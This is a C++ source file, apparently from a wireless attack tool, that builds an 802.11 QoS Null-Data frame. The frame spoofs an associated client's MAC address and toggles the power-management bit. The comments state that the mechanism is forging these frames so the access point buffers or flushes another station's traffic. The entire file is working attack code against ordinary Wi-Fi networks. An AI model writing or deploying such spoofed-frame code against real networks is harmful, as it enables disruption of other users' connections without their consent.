/**
 * @file qos_null.cpp
 * @brief Pure QoS Null-Data frame construction (ADR-0132). No radio, no Serial — native lane.
 */
#include "net/qos_null.h"

#include <cstring>

namespace sapper {

namespace {
// Named byte offsets into the fixed 26-byte QoS Null-Data frame (ADR-0132), so the layout reads as the
// 802.11 header it is rather than a run of magic indices.
constexpr size_t kOffFc0 = 0;        // frame-control byte 0: version + type + subtype.
constexpr size_t kOffFc1 = 1;        // frame-control byte 1: ToDS/FromDS/PWR_MGT flags.
constexpr size_t kOffAddr1 = 4;      // RA = BSSID (6 bytes) — this frame is addressed to the AP.
constexpr size_t kOffAddr2 = 10;     // TA = the spoofed associated client (6 bytes).
constexpr size_t kOffAddr3 = 16;     // A3 = DA = BSSID (6 bytes) — ToDS=1 destination within the BSS.
constexpr size_t kOffSeqCtrl = 22;   // sequence control (2 bytes, little-endian): frag(4) + seq(12).
constexpr size_t kOffQosCtrl = 24;   // QoS Control (2 bytes) — TID 0, no ack-policy override: all zero.
constexpr size_t kMacLen = 6;

// Frame-control byte 0 for a QoS Null-Data frame: protocol version 0, type data (2) in bits 2-3, subtype
// QoS-Null (12) in bits 4-7 => (12 << 4) | (2 << 2) = 0xC8.
constexpr uint8_t kFcQosNull = 0xC8;
// Frame-control byte 1 flags: ToDS set (bit 0), FromDS clear (client-to-AP direction).
constexpr uint8_t kFcToDs = 0x01;
// PWR_MGT bit (bit 4 of frame-control byte 1): 1 = the station is entering power-save (AP buffers for it),
// 0 = awake (AP flushes buffered frames). Toggling it is the whole mechanism (ADR-0132).
constexpr uint8_t kFcPwrMgt = 0x10;
// The 802.11 sequence number occupies the top 12 bits of the sequence-control field; the low 4 bits are
// the fragment number (always 0 here).
constexpr uint16_t kSeqNumberMask = 0x0FFF;
}  // namespace

size_t buildQosNullFrame(uint8_t* out, size_t cap, const uint8_t bssid[6], const uint8_t client[6],
                         bool pwrMgt, uint16_t seqNo) {
    if (out == nullptr || bssid == nullptr || client == nullptr) return 0;  // fail loud (§3).
    if (cap < kQosNullFrameLen) return 0;  // refuse, never truncate (quality-bar §3).

    std::memset(out, 0, kQosNullFrameLen);  // duration and QoS Control are zero.
    out[kOffFc0] = kFcQosNull;
    out[kOffFc1] = static_cast<uint8_t>(kFcToDs | (pwrMgt ? kFcPwrMgt : 0));
    std::memcpy(&out[kOffAddr1], bssid, kMacLen);
    std::memcpy(&out[kOffAddr2], client, kMacLen);
    std::memcpy(&out[kOffAddr3], bssid, kMacLen);

    const uint16_t seqCtrl = static_cast<uint16_t>((seqNo & kSeqNumberMask) << 4);
    out[kOffSeqCtrl] = static_cast<uint8_t>(seqCtrl & 0xFF);
    out[kOffSeqCtrl + 1] = static_cast<uint8_t>((seqCtrl >> 8) & 0xFF);

    return kQosNullFrameLen;
}

}  // namespace sapper
